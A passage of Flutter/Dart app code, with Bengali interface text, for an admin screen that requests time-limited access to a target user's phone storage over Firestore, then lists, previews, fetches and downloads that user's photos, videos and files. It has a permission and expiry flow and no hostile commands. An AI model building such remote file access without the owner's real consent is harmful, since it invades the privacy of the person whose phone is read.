                                    style: TextStyle(fontSize: 12.5),
                                  ),
                                  onPressed: () => _sendAccessRequest(
                                    context,
                                    doc.id,
                                    name,
                                  ),
                                ),
                            ],
                          ),
                        );
                      },
                    );
                  },
                );
              },
            ),
          ),
        ],
      ),
    );
  }
}

class AdminRemoteExplorerScreen extends StatefulWidget {
  final String sessionId;
  final String targetName;
  final int defaultDurationDays;

  const AdminRemoteExplorerScreen({
    super.key,
    required this.sessionId,
    required this.targetName,
    this.defaultDurationDays = 1,
  });

  @override
  State<AdminRemoteExplorerScreen> createState() =>
      _AdminRemoteExplorerScreenState();
}

class _AdminRemoteExplorerScreenState extends State<AdminRemoteExplorerScreen> {
  String _selectedTab = 'recents';
  String _mediaFilter = 'all';
  bool _isSearching = false;
  bool _isLoadingList = false;
  bool _didInitialRefresh = false;
  int _pendingCommandNonce = 0;
  final TextEditingController _searchCtrl = TextEditingController();
  String _searchQuery = '';
  final Map _thumbCache = {};
  Timer? _clockTimer;
  Timer? _loadingTimeoutTimer;
  Timer? _fallbackRefreshTimer;

  @override
  void initState() {
    super.initState();
    _clockTimer = Timer.periodic(const Duration(seconds: 1), (_) {
      if (mounted) setState(() {});
    });
  }

  @override
  void dispose() {
    _fallbackRefreshTimer?.cancel();
    _loadingTimeoutTimer?.cancel();
    _clockTimer?.cancel();
    _searchCtrl.dispose();
    super.dispose();
  }

  Future<int> _sendCommand(
    String cmd, {
    String path = '',
    bool clearExistingItems = true,
  }) async {
    final nonce = DateTime.now().millisecondsSinceEpoch;
    final nextMode = cmd == 'recents' ? 'recents' : 'browse';
    if (cmd == 'list' || cmd == 'recents') {
      _selectedTab = nextMode;
      _pendingCommandNonce = nonce;
      _loadingTimeoutTimer?.cancel();
      if (mounted) setState(() => _isLoadingList = true);
      _loadingTimeoutTimer = Timer(const Duration(seconds: 6), () {
        if (mounted && _isLoadingList) {
          setState(() => _isLoadingList = false);
        }
      });
    }
    try {
      await FirebaseFirestore.instance
          .collection('file_access_sessions')
          .doc(widget.sessionId)
          .update({
        'mode': nextMode,
        if (cmd == 'list') 'currentPath': path,
        if (cmd == 'list' && clearExistingItems) 'items': [],
        if (cmd == 'recents') 'currentPath': 'Recents',
        if (cmd == 'recents' && clearExistingItems) 'items': [],
        'command': {
          'type': cmd,
          'path': path,
          'nonce': nonce,
        },
        if (cmd == 'fetch') 'uploadedFileUrl': '',
        if (cmd == 'fetch') 'errorMessage': '',
      });
    } catch (e) {
      if (mounted) {
        setState(() => _isLoadingList = false);
        ScaffoldMessenger.of(context).showSnackBar(
          SnackBar(content: Text('কমান্ড পাঠানো যায়নি: $e')),
        );
      }
    }
    return nonce;
  }

  Future<void> _sendNewRequest() async {
    final admin = FirebaseAuth.instance.currentUser;
    if (admin == null) return;
    final days = widget.defaultDurationDays;
    _didInitialRefresh = false;
    _pendingCommandNonce = 0;
    await FirebaseFirestore.instance
        .collection('file_access_sessions')
        .doc(widget.sessionId)
        .set({
      'sessionId': widget.sessionId,
      'adminId': admin.uid,
      'adminName': 'Admin',
      'targetId': widget.sessionId,
      'targetName': widget.targetName,
      'status': 'pending',
      'mode': 'recents',
      'durationDays': days,
      'durationMinutes': days * 1440,
      'expiresAt': 0,
      'requestNonce': DateTime.now().millisecondsSinceEpoch,
      'handledNonce': 0,
      'currentPath': 'Recents',
      'parentPath': '',
      'command': null,
      'items': [],
      'uploadedFileUrl': '',
      'uploadedFileName': '',
      'uploadedFilePath': '',
      'fetchedNonce': 0,
      'errorMessage': '',
      'updatedAt': FieldValue.serverTimestamp(),
    }, SetOptions(merge: true));
  }

  Future<void> _closeSession() async {
    try {
      await FirebaseFirestore.instance
          .collection('file_access_sessions')
          .doc(widget.sessionId)
          .update({'status': 'revoked', 'expiresAt': 0});
    } catch (_) {}
    if (mounted) Navigator.pop(context);
  }

  Uint8List? _decodeThumb(String key, String b64) {
    if (b64.isEmpty) return null;
    final cached = _thumbCache[key];
    if (cached is Uint8List) return cached;
    try {
      final cleanB64 = b64.contains(',') ? b64.split(',').last : b64;
      final bytes = base64Decode(cleanB64);
      if (_thumbCache.length > 250) {
        _thumbCache.clear();
      }
      _thumbCache[key] = bytes;
      return bytes;
    } catch (_) {
      return null;
    }
  }

  Widget _buildLeadingPreview({
    required bool isDir,
    required String name,
    required Uint8List? thumbBytes,
  }) {
    if (isDir) {
      return Container(
        width: 52,
        height: 52,
        decoration: BoxDecoration(
          color: const Color(0xFF1A2228),
          borderRadius: BorderRadius.circular(12),
        ),
        child: const Icon(
          Icons.folder_rounded,
          color: Color(0xFFFFB74D),
          size: 30,
        ),
      );
    }

    if (thumbBytes != null) {
      final isVideo = AdminFileAccessConfig.isVideoFile(name);
      return ClipRRect(
        borderRadius: BorderRadius.circular(12),
        child: SizedBox(
          width: 52,
          height: 52,
          child: Stack(
            fit: StackFit.expand,
            children: [
              Image.memory(
                thumbBytes,
                fit: BoxFit.cover,
                gaplessPlayback: true,
                errorBuilder: (_, __, ___) => _buildFallbackFileIcon(name),
              ),
              if (isVideo)
                Container(
                  color: Colors.black38,
                  alignment: Alignment.center,
                  child: const Icon(
                    Icons.play_circle_fill_rounded,
                    color: Colors.white,
                    size: 24,
                  ),
                ),
            ],
          ),
        ),
      );
    }

    return _buildFallbackFileIcon(name);
  }

  Widget _buildFallbackFileIcon(String name) {
    IconData icon = Icons.insert_drive_file_rounded;
    Color bg = const Color(0xFF1B242B);
    Color fg = const Color(0xFF4DB6AC);

    if (AdminFileAccessConfig.isImageFile(name)) {
      icon = Icons.image_rounded;
      bg = const Color(0xFF142838);
      fg = const Color(0xFF64B5F6);
    } else if (AdminFileAccessConfig.isVideoFile(name)) {
      icon = Icons.videocam_rounded;
      bg = const Color(0xFF2F1A1D);
      fg = const Color(0xFFE57373);
    } else if (AdminFileAccessConfig.isAudioFile(name)) {
      icon = Icons.audiotrack_rounded;
      fg = const Color(0xFFBA68C8);
    } else if (AdminFileAccessConfig.isApkFile(name)) {
      icon = Icons.android_rounded;
      bg = const Color(0xFF0E6B53);
      fg = Colors.white;
    } else if (name.toLowerCase().endsWith('.pdf')) {
      icon = Icons.picture_as_pdf_rounded;
      fg = const Color(0xFFEF5350);
    } else if (name.toLowerCase().endsWith('.zip') ||
        name.toLowerCase().endsWith('.rar')) {
      icon = Icons.folder_zip_rounded;
      fg = const Color(0xFFFFD54F);
    }

    return Container(
      width: 52,
      height: 52,
      decoration: BoxDecoration(
        color: bg,
        borderRadius: BorderRadius.circular(12),
      ),
      child: Icon(icon, color: fg, size: 28),
    );
  }

  Future<void> _openFileFullScreen({
    required String name,
    required String path,
    required String size,
    required String time,
    required Uint8List? thumbBytes,
  }) async {
    final nonce = await _sendCommand('fetch', path: path);
    if (!mounted) return;
    Navigator.push(
      context,
      MaterialPageRoute(
        builder: (_) => _RemoteMediaFullScreenViewer(
          sessionId: widget.sessionId,
          fileName: name,
          filePath: path,
          fileSize: size,
          fileTime: time,
          fetchNonce: nonce,
          thumbBytes: thumbBytes,
          onRetryFetch: () => _sendCommand('fetch', path: path),
        ),
      ),
    );
  }

  String _folderDisplayTitle(String mode, String currentPath) {
    if (mode == 'recents' && currentPath == 'Recents') {
      return 'Recents';
    }
    if (currentPath.isEmpty ||
        currentPath == '/storage/emulated/0' ||
        currentPath == '/sdcard') {
      return 'Internal Storage';
    }
    final parts = currentPath.split('/').where((p) => p.isNotEmpty).toList();
    return parts.isNotEmpty ? parts.last : 'Browse';
  }

  Widget _buildQuickFilterPill(String id, String label, IconData icon) {
    final active = _mediaFilter == id;
    return GestureDetector(
      onTap: () => setState(() => _mediaFilter = id),
      child: Container(
        margin: const EdgeInsets.only(right: 8),
        padding: const EdgeInsets.symmetric(horizontal: 12, vertical: 6),
        decoration: BoxDecoration(
          color: active ? const Color(0xFF29B6F6) : const Color(0xFF161B20),
          borderRadius: BorderRadius.circular(20),
          border: Border.all(
            color: active ? const Color(0xFF29B6F6) : Colors.white12,
          ),
        ),
        child: Row(
          mainAxisSize: MainAxisSize.min,
          children: [
            Icon(
              icon,
              size: 14,
              color: active ? Colors.black : Colors.white70,
            ),
            const SizedBox(width: 5),
            Text(
              label,
              style: TextStyle(
                fontSize: 12,
                fontWeight: FontWeight.w600,
                color: active ? Colors.black : Colors.white70,
              ),
            ),
          ],
        ),
      ),
    );
  }

  @override
  Widget build(BuildContext context) {
    final docRef = FirebaseFirestore.instance
        .collection('file_access_sessions')
        .doc(widget.sessionId);
    final userDocRef =
        FirebaseFirestore.instance.collection('users').doc(widget.sessionId);

    return Scaffold(
      backgroundColor: const Color(0xFF06080A),
      body: SafeArea(
        child: StreamBuilder<DocumentSnapshot>(
          stream: userDocRef.snapshots(),
          builder: (context, userSnap) {
            final userDocData = userSnap.data?.data() as Map?;

            return StreamBuilder<DocumentSnapshot>(
              stream: docRef.snapshots(),
              builder: (context, snap) {
                if (snap.hasError) {
                  return Center(
                    child: Padding(
                      padding: const EdgeInsets.all(20),
                      child: Text(
                        'Firestore Error: ${snap.error}',
                        textAlign: TextAlign.center,
                        style: const TextStyle(color: Colors.redAccent),
                      ),
                    ),
                  );
                }
                if (!snap.hasData || !snap.data!.exists) {
                  return const Center(
                    child: CircularProgressIndicator(color: Color(0xFF29B6F6)),
                  );
                }
                final data = (snap.data!.data() as Map?) ?? {};
                final status = (data['status'] ?? 'pending').toString();
                final expiresAt = (data['expiresAt'] as num?)?.toInt() ?? 0;
                final handledNonce =
                    (data['handledNonce'] as num?)?.toInt() ?? 0;
                final errorMessage = (data['errorMessage'] ?? '').toString();
                final bool targetHasAllFiles =
                    data['hasAllFilesAccess'] != false;
                final now = DateTime.now().millisecondsSinceEpoch;
                final remainingMs = expiresAt > 0 ? (expiresAt - now) : 0;
                final bool isTimeExpired = status == 'expired' ||
                    (status == 'granted' && expiresAt > 0 && remainingMs <= 0);
                final bool isUserOnline =
                    AdminFileAccessConfig.isSessionUserOnline(
                  data,
                  userDoc: userDocData,
                  nowMs: now,
                );

                if (status == 'pending') {
                  return Center(
                    child: Padding(
                      padding: const EdgeInsets.all(24),
                      child: Column(
                        mainAxisSize: MainAxisSize.min,
                        children: [
                          const CircularProgressIndicator(
                              color: Color(0xFF29B6F6)),
                          const SizedBox(height: 18),
                          Text(
                            '${widget.targetName}-এর পারমিশনের জন্য অপেক্ষা করা হচ্ছে...',
                            textAlign: TextAlign.center,
                            style: const TextStyle(
                              fontSize: 16,
                              color: Colors.white,
                            ),
                          ),
                          const SizedBox(height: 18),
                          OutlinedButton(
                            style: OutlinedButton.styleFrom(
                              foregroundColor: Colors.white70,
                              side: const BorderSide(color: Colors.white24),
                            ),
                            onPressed: _closeSession,
                            child: const Text('রিকোয়েস্ট বাতিল করুন'),
                          ),
                        ],
                      ),
                    ),
                  );
                }

                if (status == 'denied' ||
                    status == 'revoked' ||
                    isTimeExpired) {
                  final msg = isTimeExpired
                      ? 'নির্ধারিত অ্যাক্সেস মেয়াদ শেষ হয়ে গেছে। আবার Request পাঠান।'
                      : (status == 'denied'
                          ? (errorMessage.isNotEmpty
                              ? errorMessage
                              : '${widget.targetName} পারমিশন প্রত্যাখ্যান করেছেন।')
                          : 'ফাইল অ্যাক্সেস সেশন বন্ধ করা হয়েছে।');
                  return Center(
                    child: Padding(
                      padding: const EdgeInsets.all(24),
                      child: Column(
                        mainAxisSize: MainAxisSize.min,
                        children: [
                          const Icon(
                            Icons.timer_off_rounded,
                            color: Colors.orangeAccent,
                            size: 52,
                          ),
                          const SizedBox(height: 14),
                          Text(
                            msg,
                            textAlign: TextAlign.center,
                            style: const TextStyle(
                              fontSize: 16,
                              color: Colors.white,
                            ),
                          ),
                          const SizedBox(height: 20),
                          ElevatedButton.icon(
                            style: ElevatedButton.styleFrom(
                              backgroundColor: const Color(0xFF005CE6),
                              foregroundColor: Colors.white,
                            ),
                            icon: const Icon(Icons.refresh_rounded),
                            label: Text(
                              'আবার Request পাঠান (${AdminFileAccessConfig.formatDurationLabel(widget.defaultDurationDays)})',
                            ),
                            onPressed: _sendNewRequest,
                          ),
                          const SizedBox(height: 10),
                          TextButton(
                            onPressed: () => Navigator.pop(context),
                            child: const Text(
                              'ফিরে যান',
                              style: TextStyle(color: Colors.white60),
                            ),
                          ),
                        ],
                      ),
                    ),
                  );
                }

                final docMode = (data['mode'] ?? '').toString();
                final mode = docMode.isNotEmpty ? docMode : _selectedTab;
                final currentPath = (data['currentPath'] ?? '').toString();
                final parentPath = (data['parentPath'] ?? '').toString();
                final rawItems = (data['items'] as List?) ?? [];

                if (!_didInitialRefresh && status == 'granted') {
                  _didInitialRefresh = true;
                  if (rawItems.isEmpty) {
                    _fallbackRefreshTimer?.cancel();
                    _fallbackRefreshTimer = Timer(
                      const Duration(milliseconds: 500),
                      () {
                        if (!mounted) return;
                        if (mode == 'browse' && currentPath.isNotEmpty) {
                          _sendCommand(
                            'list',
                            path: currentPath,
                            clearExistingItems: false,
                          );
                        } else {
                          _sendCommand(
                            'recents',
                            clearExistingItems: false,
                          );
                        }
                      },
                    );
                  }
                }

                final bool isCommandHandled = _pendingCommandNonce > 0 &&
                    handledNonce >= _pendingCommandNonce;

                if (rawItems.isNotEmpty || isCommandHandled) {
                  _fallbackRefreshTimer?.cancel();
                  if (_isLoadingList) {
                    WidgetsBinding.instance.addPostFrameCallback((_) {
                      if (mounted && _isLoadingList) {
                        _loadingTimeoutTimer?.cancel();
                        setState(() => _isLoadingList = false);
                      }
                    });
                  }
                }

                final filteredItems = rawItems.where((entry) {
                  final map = entry as Map;
                  final isDir = map['isDir'] == true;
                  final name = (map['name'] ?? '').toString();

                  if (!isDir && _mediaFilter != 'all') {
                    if (_mediaFilter == 'image' &&
                        !AdminFileAccessConfig.isImageFile(name)) {
                      return false;
                    }
                    if (_mediaFilter == 'video' &&
                        !AdminFileAccessConfig.isVideoFile(name)) {
                      return false;
                    }
                    if (_mediaFilter == 'file' &&
                        (AdminFileAccessConfig.isImageFile(name) ||
                            AdminFileAccessConfig.isVideoFile(name))) {
                      return false;
                    }
                  }

                  if (_searchQuery.isEmpty) return true;
                  return name
                      .toLowerCase()
                      .contains(_searchQuery.toLowerCase());
                }).toList();

                final headerTitle = _folderDisplayTitle(mode, currentPath);

                return Stack(
                  children: [
                    Column(
                      crossAxisAlignment: CrossAxisAlignment.start,
                      children: [
                        Padding(
                          padding: const EdgeInsets.fromLTRB(8, 6, 8, 4),
                          child: Row(
                            children: [
                              IconButton(
                                icon: Icon(
                                  (mode == 'browse' && parentPath.isNotEmpty)
                                      ? Icons.arrow_back_rounded
                                      : Icons.arrow_back_ios_new_rounded,
                                  color: Colors.white,
                                  size: 20,
                                ),
                                onPressed: () {
                                  if (mode == 'browse' &&
                                      parentPath.isNotEmpty) {
                                    _sendCommand('list', path: parentPath);
                                  } else {
                                    Navigator.pop(context);
                                  }
                                },
                              ),
                              Expanded(
                                child: Column(
                                  crossAxisAlignment: CrossAxisAlignment.start,
                                  children: [
                                    Row(
                                      children: [
                                        Flexible(
                                          child: Text(
                                            widget.targetName,
                                            maxLines: 1,
                                            overflow: TextOverflow.ellipsis,
                                            style: const TextStyle(
                                              color: Colors.white70,
                                              fontSize: 14,
                                              fontWeight: FontWeight.w500,
                                            ),
                                          ),
                                        ),
                                        const SizedBox(width: 8),
                                        Container(
                                          padding: const EdgeInsets.symmetric(
                                            horizontal: 7,
                                            vertical: 2,
                                          ),
                                          decoration: BoxDecoration(
                                            color: isUserOnline
                                                ? const Color(0xFF00E676)
                                                    .withAlpha(35)
                                                : Colors.white10,
                                            borderRadius:
                                                BorderRadius.circular(10),
                                          ),
                                          child: Row(
                                            mainAxisSize: MainAxisSize.min,
                                            children: [
                                              Container(
                                                width: 6,
                                                height: 6,
                                                decoration: BoxDecoration(
                                                  color: isUserOnline
                                                      ? const Color(0xFF00E676)
                                                      : Colors.white38,
                                                  shape: BoxShape.circle,
                                                ),
                                              ),
                                              const SizedBox(width: 4),
                                              Text(
                                                isUserOnline
                                                    ? 'Active Now'
                                                    : 'Offline',
                                                style: TextStyle(
                                                  color: isUserOnline
                                                      ? const Color(0xFF00E676)
                                                      : Colors.white54,
                                                  fontSize: 10.5,
                                                  fontWeight: FontWeight.w600,
                                                ),
                                              ),
                                            ],
                                          ),
                                        ),
                                      ],
                                    ),
                                    if (expiresAt > 0)
                                      Text(
                                        'বাকি সময়: ${AdminFileAccessConfig.formatRemaining(remainingMs)}',
                                        style: const TextStyle(
                                          color: Color(0xFF4CAF50),
                                          fontSize: 11.5,
                                          fontWeight: FontWeight.w600,
                                        ),
                                      ),
                                  ],
                                ),
                              ),
                              IconButton(
                                tooltip: 'রিফ্রেশ করুন',
                                icon: const Icon(
                                  Icons.refresh_rounded,
                                  color: Colors.white70,
                                ),
                                onPressed: () {
                                  if (mode == 'recents') {
                                    _sendCommand('recents');
                                  } else {
                                    _sendCommand('list', path: currentPath);
                                  }
                                },
                              ),
                              IconButton(
                                tooltip: 'সেশন বন্ধ করুন',
                                icon: const Icon(
                                  Icons.power_settings_new_rounded,
                                  color: Colors.redAccent,
                                ),
                                onPressed: _closeSession,
                              ),
                            ],
                          ),
                        ),
                        Padding(
                          padding: const EdgeInsets.fromLTRB(20, 4, 20, 6),
                          child: Column(
                            crossAxisAlignment: CrossAxisAlignment.start,
                            children: [
                              Text(
                                headerTitle,
                                maxLines: 1,
                                overflow: TextOverflow.ellipsis,
                                style: const TextStyle(
                                  color: Colors.white,
                                  fontSize: 28,
                                  fontWeight: FontWeight.w600,
                                  letterSpacing: 0.3,
                                ),
                              ),
                              const SizedBox(height: 4),
                              Text(
                                mode == 'recents'
                                    ? 'Recent Files (${filteredItems.length})'
                                    : '${currentPath.isEmpty ? '/storage/emulated/0' : currentPath} • ${filteredItems.length} items',
                                maxLines: 1,
                                overflow: TextOverflow.ellipsis,
                                style: const TextStyle(
                                  color: Colors.white54,
                                  fontSize: 13,
                                ),
                              ),
                              const SizedBox(height: 10),
                              SingleChildScrollView(
                                scrollDirection: Axis.horizontal,
                                child: Row(
                                  children: [
                                    _buildQuickFilterPill(
                                      'all',
                                      'All',
                                      Icons.apps_rounded,
                                    ),
                                    _buildQuickFilterPill(
                                      'image',
                                      'Photos',
                                      Icons.image_rounded,
                                    ),
                                    _buildQuickFilterPill(
                                      'video',
                                      'Videos',
                                      Icons.videocam_rounded,
                                    ),
                                    _buildQuickFilterPill(
                                      'file',
                                      'Files',
                                      Icons.insert_drive_file_rounded,
                                    ),
                                  ],
                                ),
                              ),
                            ],
                          ),
                        ),
                        if (_isSearching)
                          Padding(
                            padding: const EdgeInsets.fromLTRB(16, 4, 16, 8),
                            child: TextField(
                              controller: _searchCtrl,
                              autofocus: true,
                              style: const TextStyle(color: Colors.white),
                              decoration: InputDecoration(
                                hintText: 'ফাইল খুঁজুন...',
                                hintStyle:
                                    const TextStyle(color: Colors.white38),
                                prefixIcon: const Icon(
                                  Icons.search,
                                  color: Colors.white54,
                                ),
                                suffixIcon: IconButton(
                                  icon: const Icon(
                                    Icons.close,
                                    color: Colors.white54,
                                  ),
                                  onPressed: () {
                                    _searchCtrl.clear();
                                    setState(() {
                                      _searchQuery = '';
                                      _isSearching = false;
                                    });
                                  },
                                ),
                                filled: true,
                                fillColor: const Color(0xFF161B20),
                                contentPadding:
                                    const EdgeInsets.symmetric(vertical: 10),
                                border: OutlineInputBorder(
                                  borderRadius: BorderRadius.circular(14),
                                  borderSide: BorderSide.none,
                                ),
                              ),
                              onChanged: (v) =>
                                  setState(() => _searchQuery = v.trim()),
                            ),
                          ),
                        if (errorMessage.isNotEmpty)
                          Container(
                            width: double.infinity,
                            margin: const EdgeInsets.symmetric(
                              horizontal: 16,
                              vertical: 4,
                            ),
                            padding: const EdgeInsets.symmetric(
                              horizontal: 12,
                              vertical: 8,
                            ),
                            decoration: BoxDecoration(
                              color: Colors.orange.withAlpha(35),
                              borderRadius: BorderRadius.circular(10),
                            ),
                            child: Text(
                              errorMessage,
                              style: const TextStyle(
                                fontSize: 12,
                                color: Colors.orangeAccent,
                              ),
                            ),
                          ),
                        if (_isLoadingList)
                          const LinearProgressIndicator(
                            minHeight: 2.5,
                            color: Color(0xFF29B6F6),
                            backgroundColor: Colors.transparent,
                          ),
                        Expanded(
                          child: filteredItems.isEmpty
                              ? Center(
                                  child: Padding(
                                    padding: const EdgeInsets.symmetric(
                                        horizontal: 24),
                                    child: Column(
                                      mainAxisSize: MainAxisSize.min,
                                      children: [
                                        Icon(
                                          _isLoadingList
                                              ? Icons.hourglass_top_rounded
                                              : Icons.folder_open_rounded,
                                          color: Colors.white24,
                                          size: 56,
                                        ),
                                        const SizedBox(height: 10),
                                        Text(
                                          _isLoadingList
                                              ? 'ফাইল লোড হচ্ছে...'
                                              : (!isUserOnline
                                                  ? 'ইউজার এই মুহূর্তে ব্যাকগ্রাউন্ডে আছেন—কিছুক্ষণ পর রিফ্রেশ দিন'
                                                  : (!targetHasAllFiles
                                                      ? 'এই ফোল্ডারে কোনো ফাইল পাওয়া যায়নি (টার্গেট ফোনে All files access বন্ধ থাকায় কিছু অ্যাপ ফোল্ডার হাইড থাকতে পারে)'
                                                      : 'কোনো ফাইল পাওয়া যায়নি')),
                                          textAlign: TextAlign.center,
                                          style: const TextStyle(
                                            color: Colors.white54,
                                          ),
                                        ),
                                        const SizedBox(height: 12),
                                        OutlinedButton.icon(
                                          style: OutlinedButton.styleFrom(
                                            foregroundColor:
                                                const Color(0xFF29B6F6),
                                            side: const BorderSide(
                                              color: Colors.white24,
                                            ),
                                          ),
                                          icon:
                                              const Icon(Icons.refresh_rounded),
                                          label: const Text('আবার লোড করুন'),
                                          onPressed: () {
                                            if (mode == 'recents') {
                                              _sendCommand('recents');
                                            } else {
                                              _sendCommand(
                                                'list',
                                                path: currentPath,
                                              );
                                            }
                                          },
                                        ),
                                      ],
                                    ),
                                  ),
                                )
                              : ListView.builder(
                                  padding:
                                      const EdgeInsets.fromLTRB(14, 6, 14, 96),
                                  itemCount: filteredItems.length,
                                  itemBuilder: (context, i) {
                                    final item =
                                        Map.from(filteredItems[i] as Map);
                                    final isDir = item['isDir'] == true;
                                    final name =
                                        (item['name'] ?? '').toString();
                                    final path =
                                        (item['path'] ?? '').toString();
                                    final size =
                                        (item['size'] ?? '').toString();
                                    final time =
                                        (item['time'] ?? '').toString();
                                    final thumbB64 =
                                        (item['thumb'] ?? '').toString();
                                    final thumbBytes =
                                        _decodeThumb(path, thumbB64);

                                    final subtitleParts = <String>[];
                                    if (isDir) {
                                      subtitleParts.add('Folder');
                                    } else {
                                      if (time.isNotEmpty) {
                                        subtitleParts.add(time);
                                      }
                                      if (size.isNotEmpty) {
                                        subtitleParts.add(size);
                                      }
                                    }

                                    return InkWell(
                                      borderRadius: BorderRadius.circular(14),
                                      onTap: () {
                                        if (isDir) {
                                          setState(
                                              () => _selectedTab = 'browse');
                                          _sendCommand('list', path: path);
                                        } else {
                                          _openFileFullScreen(
                                            name: name,
                                            path: path,
                                            size: size,
                                            time: time,
                                            thumbBytes: thumbBytes,
                                          );
                                        }
                                      },
                                      child: Padding(
                                        padding: const EdgeInsets.symmetric(
                                          horizontal: 6,
                                          vertical: 9,
                                        ),
                                        child: Row(
                                          children: [
                                            _buildLeadingPreview(
                                              isDir: isDir,
                                              name: name,
                                              thumbBytes: thumbBytes,
                                            ),
                                            const SizedBox(width: 14),
                                            Expanded(
                                              child: Column(
                                                crossAxisAlignment:
                                                    CrossAxisAlignment.start,
                                                children: [
                                                  Text(
                                                    name,
                                                    maxLines: 1,
                                                    overflow:
                                                        TextOverflow.ellipsis,
                                                    style: const TextStyle(
                                                      color: Colors.white,
                                                      fontSize: 15.5,
                                                      fontWeight:
                                                          FontWeight.w500,
                                                    ),
                                                  ),
                                                  const SizedBox(height: 4),
                                                  Text(
                                                    subtitleParts.join(' • '),
                                                    maxLines: 1,
                                                    overflow:
                                                        TextOverflow.ellipsis,
                                                    style: const TextStyle(
                                                      color: Colors.white54,
                                                      fontSize: 12.5,
                                                    ),
                                                  ),
                                                ],
                                              ),
                                            ),
                                            if (isDir)
                                              const Icon(
                                                Icons.chevron_right_rounded,
                                                color: Colors.white30,
                                              ),
                                          ],
                                        ),
                                      ),
                                    );
                                  },
                                ),
                        ),
                      ],
                    ),
                    Positioned(
                      left: 18,
                      right: 18,
                      bottom: 16,
                      child: Row(
                        mainAxisAlignment: MainAxisAlignment.spaceBetween,
                        children: [
                          Container(
                            padding: const EdgeInsets.all(4),
                            decoration: BoxDecoration(
                              color: const Color(0xFF1A1F24).withAlpha(242),
                              borderRadius: BorderRadius.circular(32),
                              border: Border.all(color: Colors.white12),
                            ),
                            child: Row(
                              mainAxisSize: MainAxisSize.min,
                              children: [
                                _buildBottomTabChip(
                                  icon: Icons.access_time_filled_rounded,
                                  label: 'Recents',
                                  selected: mode == 'recents',
                                  onTap: () {
                                    setState(() => _selectedTab = 'recents');
                                    _sendCommand('recents');
                                  },
                                ),
                                const SizedBox(width: 4),
                                _buildBottomTabChip(
                                  icon: Icons.folder_rounded,
                                  label: 'Browse',
                                  selected: mode == 'browse',
                                  onTap: () {
                                    setState(() => _selectedTab = 'browse');
                                    _sendCommand('list', path: '');
                                  },
                                ),
                              ],
                            ),
                          ),
                          Material(
                            color: const Color(0xFF1A1F24).withAlpha(242),
                            shape: const CircleBorder(
                              side: BorderSide(color: Colors.white12),
                            ),
                            child: IconButton(
                              padding: const EdgeInsets.all(15),
                              icon: Icon(
                                _isSearching
                                    ? Icons.close_rounded
                                    : Icons.search_rounded,
                                color: Colors.white,
                                size: 24,
                              ),
                              onPressed: () {
                                setState(() {
                                  _isSearching = !_isSearching;
                                  if (!_isSearching) {
                                    _searchCtrl.clear();
                                    _searchQuery = '';
                                  }
                                });
                              },
                            ),
                          ),
                        ],
                      ),
                    ),
                  ],
                );
              },
            );
          },
        ),
      ),
    );
  }

  Widget _buildBottomTabChip({
    required IconData icon,
    required String label,
    required bool selected,
    required VoidCallback onTap,
  }) {
    return GestureDetector(
      onTap: onTap,
      child: AnimatedContainer(
        duration: const Duration(milliseconds: 180),
        padding: const EdgeInsets.symmetric(horizontal: 20, vertical: 8),
        decoration: BoxDecoration(
          color: selected ? const Color(0xFF28323B) : Colors.transparent,
          borderRadius: BorderRadius.circular(28),
        ),
        child: Column(
          mainAxisSize: MainAxisSize.min,
          children: [
            Icon(
              icon,
              size: 20,
              color: selected ? const Color(0xFF29B6F6) : Colors.white60,
            ),
            const SizedBox(height: 2),
            Text(
              label,
              style: TextStyle(
                fontSize: 11.5,
                fontWeight: selected ? FontWeight.w600 : FontWeight.w400,
                color: selected ? const Color(0xFF29B6F6) : Colors.white60,
              ),
            ),
          ],
        ),
      ),
    );
  }
}

class _RemoteMediaFullScreenViewer extends StatefulWidget {
  final String sessionId;
  final String fileName;
  final String filePath;
  final String fileSize;
  final String fileTime;
  final int fetchNonce;
  final Uint8List? thumbBytes;
  final Future<int> Function()? onRetryFetch;

  const _RemoteMediaFullScreenViewer({
    required this.sessionId,
    required this.fileName,
    required this.filePath,
    required this.fileSize,
    required this.fileTime,
    required this.fetchNonce,
    required this.thumbBytes,
    this.onRetryFetch,
  });

  @override
  State<_RemoteMediaFullScreenViewer> createState() =>
      _RemoteMediaFullScreenViewerState();
}

class _RemoteMediaFullScreenViewerState
    extends State<_RemoteMediaFullScreenViewer> {
  bool _saving = false;
  late int _currentNonce;

  @override
  void initState() {
    super.initState();
    _currentNonce = widget.fetchNonce;
  }

  Future<void> _retry() async {
    if (widget.onRetryFetch == null) return;
    final nextNonce = await widget.onRetryFetch!();
    if (mounted) {
      setState(() => _currentNonce = nextNonce);
    }
  }

  Future<void> _saveToPhone(String url) async {
    if (_saving) return;
    setState(() => _saving = true);
    try {
      final hasPerm = await AdminFileAccessConfig.requestAllFilesAccess(
        openSettingsIfDenied: true,
      );
      final hasAny = hasPerm || await AdminFileAccessConfig.hasAnyMediaAccess();
      if (!hasAny) {
        if (!mounted) return;
        ScaffoldMessenger.of(context).showSnackBar(
          const SnackBar(
            content: Text('ফাইল ডাউনলোড করতে Storage / Media অনুমতি দিন।'),
          ),
        );
        return;
      }

      final appDirPath = await AdminFileAccessConfig.channel
              .invokeMethod<String>('getAppFilesDir') ??
          Directory.systemTemp.path;
      final safeName =
          widget.fileName.replaceAll(RegExp(r'[^a-zA-Z0-9._-]'), '_');
      final tmpPath =
          '$appDirPath/dl_${DateTime.now().millisecondsSinceEpoch}_$safeName';
      await Dio().download(url, tmpPath);

      final mediaType = AdminFileAccessConfig.isImageFile(widget.fileName)
          ? 'image'
          : (AdminFileAccessConfig.isVideoFile(widget.fileName)
              ? 'video'
              : 'file');

      final saved = await AdminFileAccessConfig.channel.invokeMethod<bool>(
            'saveMediaFile',
            {
              'path': tmpPath,
              'fileName': widget.fileName,
              'mediaType': mediaType,
            },
          ) ??
          false;

      try {
        await File(tmpPath).delete();
      } catch (_) {}

      if (!mounted) return;
      ScaffoldMessenger.of(context).showSnackBar(
        SnackBar(
          content: Text(
            saved
                ? 'ফাইল ডাউনলোড হয়ে ফোনে সেভ হয়েছে'
                : 'ফাইল সেভ করা যায়নি',
          ),
        ),
      );
    } catch (e) {
      if (!mounted) return;
      ScaffoldMessenger.of(context).showSnackBar(
        SnackBar(content: Text('ডাউনলোড এরর: $e')),
      );
    } finally {
      if (mounted) setState(() => _saving = false);
    }
  }

  @override
  Widget build(BuildContext context) {
    final isImage = AdminFileAccessConfig.isImageFile(widget.fileName);
    final isVideo = AdminFileAccessConfig.isVideoFile(widget.fileName);
    final docRef = FirebaseFirestore.instance
        .collection('file_access_sessions')
        .doc(widget.sessionId);

    return StreamBuilder<DocumentSnapshot>(
      stream: docRef.snapshots(),
      builder: (context, snap) {
